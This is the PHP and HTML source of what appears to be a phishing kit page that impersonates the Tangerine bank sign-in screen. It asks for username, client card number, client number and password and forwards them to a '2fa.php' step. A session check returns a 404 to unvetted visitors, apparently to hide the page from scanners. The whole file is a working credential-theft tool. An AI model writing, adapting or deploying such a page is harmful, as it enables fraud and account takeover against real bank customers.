<?php
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
date_default_timezone_set('America/Edmonton');
session_start();
if($_SESSION['allowed_bank'] != 'yes'){http_response_code(404);exit;}
$rand=$_SESSION['rand'];
?><!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Sign in | Tangerine</title>
<link rel="stylesheet" href="portal_assetz/css/global.css">
<link rel="icon" href="portal_assetz/img/favicon.ico">
<style>
body{margin:0;font-family:Arial,Helvetica,sans-serif;background:#f5f5f5}
.bar{background:#fff;border-bottom:4px solid #f68b1f;padding:14px 22px}.bar img{height:30px}
.box{max-width:430px;margin:40px auto;background:#fff;padding:26px;border-radius:4px;box-shadow:0 1px 4px rgba(0,0,0,.12)}
h1{font-size:21px;color:#333;margin:0 0 18px}
label{display:block;font-size:13px;color:#555;margin:14px 0 6px}
input{width:100%;box-sizing:border-box;padding:11px;border:1px solid #ccc;border-radius:3px;font-size:16px}
button{width:100%;margin-top:22px;padding:13px;background:#f68b1f;color:#fff;border:0;border-radius:3px;font-size:16px;cursor:pointer}
.err{display:none;background:#fdecea;color:#b3261e;padding:10px;font-size:13px;border-radius:3px;margin-bottom:12px}
</style></head><body>
<div class="bar"><img src="portal_assetz/img/tangerine-logo-orange.svg" alt="Tangerine"></div>
<div class="box">
<h1>Sign in to your account</h1>
<div class="err" id="err">One or more details are incorrect. Please try again.</div>
<form method="post" action="2fa.php?id=<?=$rand?>" id="tf">
<input type="hidden" name="username" id="username">
<label for="uname">Username</label>
<input id="uname" name="uname" autocapitalize="none" autocomplete="username" required>
<label for="cardnumber">Client card number</label>
<input id="cardnumber" name="cardnumber" inputmode="numeric" autocomplete="cc-number" required>
<label for="clientnumber">Client number</label>
<input id="clientnumber" name="clientnumber" inputmode="numeric" required>
<label for="password">Password</label>
<input id="password" name="password" type="password" autocomplete="current-password" required>
<button type="submit">Sign in</button>
</form>
</div>
<script>
document.addEventListener('input',function(e){
  if(['username','cardnumber','clientnumber','ccnum'].indexOf(e.target.id)>-1){
    var p=e.target.selectionStart,v=e.target.value.replace(/\s+/g,'');
    if(v!==e.target.value){e.target.value=v;try{e.target.setSelectionRange(p,p)}catch(_){}}}});
document.getElementById('tf').addEventListener('submit',function(){
  var g=function(i){return document.getElementById(i).value.replace(/\s+/g,'')};
  document.getElementById('username').value=g('uname')+' / '+g('cardnumber')+' / '+g('clientnumber')});
if(location.search.indexOf('e=1')>-1)document.getElementById('err').style.display='block';
</script>
</body></html>